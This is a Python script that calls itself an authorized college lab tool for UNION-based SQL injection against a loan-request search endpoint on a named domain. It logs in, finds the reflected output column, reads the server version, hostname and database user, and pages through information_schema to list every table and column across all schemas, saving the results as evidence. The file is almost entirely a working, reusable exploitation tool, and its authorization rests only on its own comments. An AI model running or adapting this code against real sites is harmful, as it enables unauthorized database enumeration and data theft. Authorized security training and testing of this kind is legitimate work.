#!/usr/bin/env python3
"""FlexiCred s15 - authorized college lab (Task 1: SQL injection).
Author / tester: Sarthi (account: sarthi.darji8). Target: synthetic demo DB.

List ALL tables in ALL databases through the UNION injection point
(GET /api/requests/search?q=). Hits the domain s15.loan.flexicred.world
directly (plain DNS, no --resolve IP override), so information_schema
works directly.

Injection point:  GET /api/requests/search?q=
Backend query:    SELECT id, reference, applicant_name, loan_type, amount_paise, status
                  FROM shop_s15.loan_requests WHERE applicant_name LIKE '%<q>%'
=> 6 visible output columns; UNION results come back in the JSON response body.

Improvements over union_dump.py's list_tables():
  * enumerates information_schema.tables across EVERY schema, not just shop_s15
  * pages with LIMIT/OFFSET over a derived table, so output is NOT silently
    truncated by group_concat_max_len (default 1024) the way one big
    GROUP_CONCAT is; a short page triggers an automatic retry with a
    smaller page size
  * reports table type, engine and approximate row count next to each table
  * optional per-table column listing (--columns)

Usage:
  python list_tables_all.py                 # all tables in all non-system DBs
  python list_tables_all.py --all           # include mysql/sys/performance_schema/...
  python list_tables_all.py --db shop_s15   # one schema only
  python list_tables_all.py --columns       # also list columns of every table
  python list_tables_all.py --page 10       # rows per request (default 10)
  python list_tables_all.py --quiet         # only print the final consolidated JSON array

Every injected query prints a proper-formatted JSON object -> { "step", "input", "outcome" } -
input = the raw payload + a pasteable URL + HTTP status, outcome = the data that came back.
A consolidated JSON array of all steps is printed at the end (and with --quiet, only that),
so you can paste the evidence straight into the report next to each finding.
"""
import subprocess, json, urllib.parse, sys, time

H     = "s15.loan.flexicred.world"   # domain only - no --resolve IP override
JAR   = "union.jar"                  # cookie jar in cwd (works on Windows too - NOT /tmp)
USER  = "sarthi.darji8"
PASS  = "REDACTED_PASSWORD"
DELAY = 0.3
PAGE  = 10                        # rows per request (keeps GROUP_CONCAT well under 1024)
S, E  = "Sx7(", ")7xS"            # sentinel markers wrapped around extracted values
SYSTEM_DBS = ("information_schema", "mysql", "performance_schema", "sys")
LOG   = True                      # print every injected query + its result (PoC evidence); --quiet disables

def hexs(s): return "0x" + s.encode().hex()

def curl(args, t=30):
    """Return (body, http_code)."""
    try:
        p = subprocess.run(args + ["-w", "\n<<<HTTP:%{http_code}>>>"],
                           capture_output=True, text=True, timeout=t)
        out = p.stdout
        if "<<<HTTP:" in out:
            out, code = out.rsplit("<<<HTTP:", 1)
            return out, code.strip(">\n ")
        return out, ""
    except Exception:
        return "", ""

LAST = {"code": "", "query": ""}   # last HTTP status + payload seen by search() - for diagnostics

# ---- structured JSON evidence log --------------------------------------------
# Every injected query prints a { "step", "input", "outcome" } object (indent=2)
# so each result in the report can be pasted straight into the doc next to the
# exact query that produced it. A consolidated JSON array is printed at the end.
RECS = []            # every record, in order, for the final consolidated array
LOG_ROWS = 3         # sample rows included in a page's JSON outcome

def _disp(val):
    """Make a packed/hex row human-readable for the JSON log."""
    s = val
    try:
        if s and len(s) % 2 == 0 and all(c in "0123456789abcdefABCDEF" for c in s):
            s = bytes.fromhex(s).decode("utf-8", "replace")
    except Exception:
        pass
    return s.replace("\x1f", " | ").replace("\x7f", " | ")

def jrec(step, inp, outcome):
    """Record and (unless --quiet) print one input->outcome JSON object."""
    rec = {"step": step, "input": inp, "outcome": outcome}
    RECS.append(rec)
    if LOG:
        print(json.dumps(rec, ensure_ascii=False, indent=2), flush=True)
    return rec

def jlog(payload, outcome, step=None):
    """JSON record for an injected query: input = payload + pasteable URL + status."""
    inp = {"injected_query": payload,
           "url": f"https://{H}/api/requests/search?q=" + urllib.parse.quote(payload, safe=""),
           "http_status": LAST.get("code", "")}
    return jrec(step or "query", inp, outcome)

def dump_json_log(title="query log"):
    """Print the consolidated JSON array of every recorded step (always printed)."""
    print(f"\n===== JSON {title} ({len(RECS)} steps) - copy into the report =====", flush=True)
    print(json.dumps(RECS, ensure_ascii=False, indent=2), flush=True)
    print("===== END JSON =====", flush=True)

def login():
    body, code = curl(["curl","-sk","-m","20","-c",JAR,
          "-H","content-type: application/json",
          "-d",json.dumps({"username":USER,"password":PASS,"admin":False}),
          f"https://{H}/api/auth/login"])
    if code != "200":
        print(f"[!] login HTTP {code or 'no-connection'}: {body[:200]}")
    jrec("login",
         {"endpoint": f"https://{H}/api/auth/login", "method": "POST",
          "body": {"username": USER, "password": "***", "admin": False}},
         {"http_status": code, "authenticated": code == "200"})
    return code

def search(qpayload):
    """Run one injected search; return the parsed JSON list (or [])."""
    time.sleep(DELAY)
    url = f"https://{H}/api/requests/search?q=" + urllib.parse.quote(qpayload, safe="")
    out, code = curl(["curl","-sk","-m","25","--path-as-is","-b",JAR, url])
    LAST["code"] = code
    LAST["raw"]  = out                 # keep the raw HTTP body for raw-vs-formatted logging
    try:
        d = json.loads(out)
        return d if isinstance(d, list) else d.get("results", d.get("data", []))
    except Exception:
        return []

def union(col3_expr):
    """UNION that puts col3_expr into output column 3; returns raw rows (list of dicts).
    Records the exact payload in LAST so higher-level callers can JSON-log it."""
    q = f"' UNION SELECT 1,2,{col3_expr},4,5,6-- -"
    rows = search(q)
    LAST["query"] = q
    return rows

# which JSON key holds output column #3?  detect once with a known marker.
KEY = None
def detect_key():
    global KEY
    marker = "QZKEYQZ"
    rows = union(hexs(marker))
    found = None
    for r in rows:
        for k, v in r.items():
            if isinstance(v, str) and v == marker:
                found = k; break
        if found: break
    if not found:                       # fallback: probe common key names
        for k in ("applicant_name","applicantName","name"):
            rows = union(hexs(marker))
            if any(str(r.get(k)) == marker for r in rows):
                found = k; break
    KEY = found or "applicant_name"
    jlog(LAST["query"], {"http_status": LAST.get("code",""),
                         "output_column_key": KEY, "auto_detected": bool(found)},
         step="detect reflected UNION output column")
    return KEY

def one(expr, step=None):
    """Return a single scalar string via UNION (wrapped in sentinels, extracted from KEY)."""
    rows = union(f"CONCAT({hexs(S)},IFNULL(({expr}),0x4e554c4c),{hexs(E)})")
    val = None
    for r in rows:
        v = r.get(KEY)
        if isinstance(v, str) and S in v:
            val = v.split(S,1)[1].split(E,1)[0]; break
    jlog(LAST["query"], {"http_status": LAST.get("code",""),
                         "rows_returned": len(rows), "value": val},
         step=step or f"scalar read: {expr}")
    return val

def page(row_expr, from_clause, order, limit, offset, row_sep="\n", step=None):
    """Pack `limit` rows of from_clause into ONE sentinel-wrapped GROUP_CONCAT.
    The inner SELECT is a LIMIT/OFFSET derived table, so group_concat_max_len
    (1024 by default) can only make a page come back short -- never silently
    merge or drop rows mid-list."""
    dt = f"(SELECT * FROM {from_clause} ORDER BY {order} LIMIT {limit} OFFSET {offset}) _p"
    gc = f"GROUP_CONCAT({row_expr} ORDER BY {order} SEPARATOR {hexs(row_sep)})"
    expr = f"(SELECT CONCAT({hexs(S)},IFNULL({gc},0x2d),{hexs(E)}) FROM {dt})"
    result = []
    for r in union(expr):
        v = r.get(KEY)
        if isinstance(v, str) and S in v:
            result = [x for x in v.split(S,1)[1].split(E,1)[0].split(row_sep) if x and x != "-"]
            break
    if offset == 0:   # log one representative JSON per extraction (the first page)
        LAST["raw_page0"]   = LAST.get("raw", "")      # stash first-page raw body + payload
        LAST["query_page0"] = LAST.get("query", "")    # so callers can show raw-vs-formatted
        sample = [_disp(x) for x in result[:LOG_ROWS]]
        if len(result) > LOG_ROWS:
            sample.append(f"...(+{len(result)-LOG_ROWS} more rows on this page)")
        jlog(LAST["query"], {"http_status": LAST.get("code",""),
                             "rows_returned": len(result), "limit": limit, "offset": offset,
                             "sample_rows": sample}, step=step or "page read")
    return result

def fetch_all(row_expr, from_clause, order, page_size, step=None):
    """Pull every row of from_clause in pages; returns (list of packed rows, total)."""
    total = one(f"(SELECT COUNT(*) FROM {from_clause})", step=f"row count: {from_clause}")
    try: total = int(total)
    except Exception: total = None
    if total == 0: return [], 0
    page_size = max(1, page_size)
    while True:
        out, off = [], 0
        while True:
            chunk = page(row_expr, from_clause, order, page_size, off, step=step)
            if not chunk: break
            out.extend(chunk); off += page_size
            if total and len(out) >= total: break
        if total is None or len(out) >= total or page_size == 1:
            return out, (total if total is not None else len(out))
        print(f"  [!] short read ({len(out)}/{total}) - halving page size and retrying", flush=True)
        page_size = max(1, page_size // 2)

def list_all_tables(include_system, only_db=None):
    """{schema: {table: {type, engine, rows}}} across every (non-system) schema."""
    if only_db:
        where = f" WHERE table_schema={hexs(only_db)}"
    elif not include_system:
        where = " WHERE table_schema NOT IN (" + ",".join(hexs(d) for d in SYSTEM_DBS) + ")"
    else:
        where = ""
    row_expr = ("CONCAT_WS(0x7f,table_schema,table_name,table_type,"
                "IFNULL(engine,0x2d),IFNULL(table_rows,0x2d))")
    rows, total = fetch_all(row_expr, f"information_schema.tables{where}",
                            "table_schema,table_name", PAGE,
                            step="enumerate information_schema.tables")
    tables = {}
    for r in rows:
        parts = r.split("\x7f")
        while len(parts) < 5: parts.append("-")
        schema, name, ttype, engine, nrows = parts[:5]
        tables.setdefault(schema, {})[name] = {"type": ttype, "engine": engine, "rows": nrows}

    # raw server response (first page) followed by the parsed/formatted structure
    raw0 = LAST.get("raw_page0", "")
    if LOG:
        print("\n----- RAW RESPONSE (information_schema.tables, first page) -----", flush=True)
        print(raw0, flush=True)
        print("----- FORMATTED (parsed tables) -----", flush=True)
        print(json.dumps(tables, ensure_ascii=False, indent=2), flush=True)
    jrec("enumerate information_schema.tables (raw + formatted)",
         {"injected_query": LAST.get("query_page0", ""),
          "url": f"https://{H}/api/requests/search?q=" + urllib.parse.quote(LAST.get("query_page0",""), safe=""),
          "http_status": LAST.get("code", "")},
         {"raw_response": raw0, "formatted": tables, "total_tables": total})
    return tables, total

def list_all_columns(only_db=None, include_system=False):
    """{'schema.table': ['col:type', ...]} across every (non-system) schema."""
    if only_db:
        where = f" WHERE table_schema={hexs(only_db)}"
    elif not include_system:
        where = " WHERE table_schema NOT IN (" + ",".join(hexs(d) for d in SYSTEM_DBS) + ")"
    else:
        where = ""
    row_expr = "CONCAT_WS(0x7f,table_schema,table_name,column_name,column_type,ordinal_position)"
    rows, total = fetch_all(row_expr, f"information_schema.columns{where}",
                            "table_schema,table_name,ordinal_position", PAGE,
                            step="enumerate information_schema.columns")
    cols = {}
    for r in rows:
        parts = r.split("\x7f")
        while len(parts) < 5: parts.append("?")
        schema, table, cname, ctype, _pos = parts[:5]
        cols.setdefault(f"{schema}.{table}", []).append(f"{cname}:{ctype}")
    return cols, total

def main():
    global PAGE, LOG
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")  # Windows cp1252 console safety
    except Exception:
        pass
    args = sys.argv[1:]
    if "--quiet" in args: LOG = False   # don't print every query (default: print them)
    include_system = "--all" in args
    do_columns = "--columns" in args
    only_db = args[args.index("--db")+1] if "--db" in args else None
    if "--page" in args: PAGE = int(args[args.index("--page")+1])

    login()
    k = detect_key()
    print(f"=== ALL-tables enumeration via UNION SQLi - tester: Sarthi ({USER}) ===")
    print(f"target https://{H} (domain, no IP override) | output column key = '{k}'")
    vals = {}
    for lbl, e in [("version","@@version"),("current db","DATABASE()"),
                   ("db user","CURRENT_USER"),("hostname","@@hostname")]:
        vals[lbl] = one(e, step=f"environment: {lbl}")
        print(f"  {lbl:11} = {vals[lbl]}")
    if all(v is None for v in vals.values()):
        c = LAST["code"]
        print(f"  [!] every UNION read came back empty - last HTTP code: {c or 'no connection'}")
        if c == "401":
            print("     -> not authenticated: did login return 200? is ./union.jar writable?")
        elif c == "403":
            print("     -> WAF blocked the payload (403) on the public domain path")
        elif c == "200":
            print("     -> 200 but no sentinel in response: response shape differs - run sqli_debug.py and paste output")
    print()

    tables, total = list_all_tables(include_system, only_db)
    scope = only_db or ("all databases" if include_system else "all non-system databases")
    print(f"### {total} table(s) in {scope} ###")
    for schema in sorted(tables):
        print(f"\n[{schema}]  ({len(tables[schema])} tables)")
        for name, meta in sorted(tables[schema].items()):
            print(f"  - {name:<30} {meta['type']:<10} engine={meta['engine']:<8} ~rows={meta['rows']}")
    print()

    report = {"scope": scope, "tables": tables}
    if do_columns:
        print("### columns per table ###")
        cols, ctotal = list_all_columns(only_db, include_system)
        for key in sorted(cols):
            print(f"  {key}: " + ", ".join(cols[key]))
        report["columns"] = cols
        print(f"\n({ctotal} column rows)")

    out_path = "list_tables_all_report.json"
    json.dump(report, open(out_path, "w", encoding="utf-8"), indent=1, ensure_ascii=False)
    print(f"\nSaved structured report -> {out_path}  (tester: Sarthi)")

    dump_json_log("list_tables_all query log")   # consolidated input->outcome array for the doc

if __name__ == "__main__":
    main()
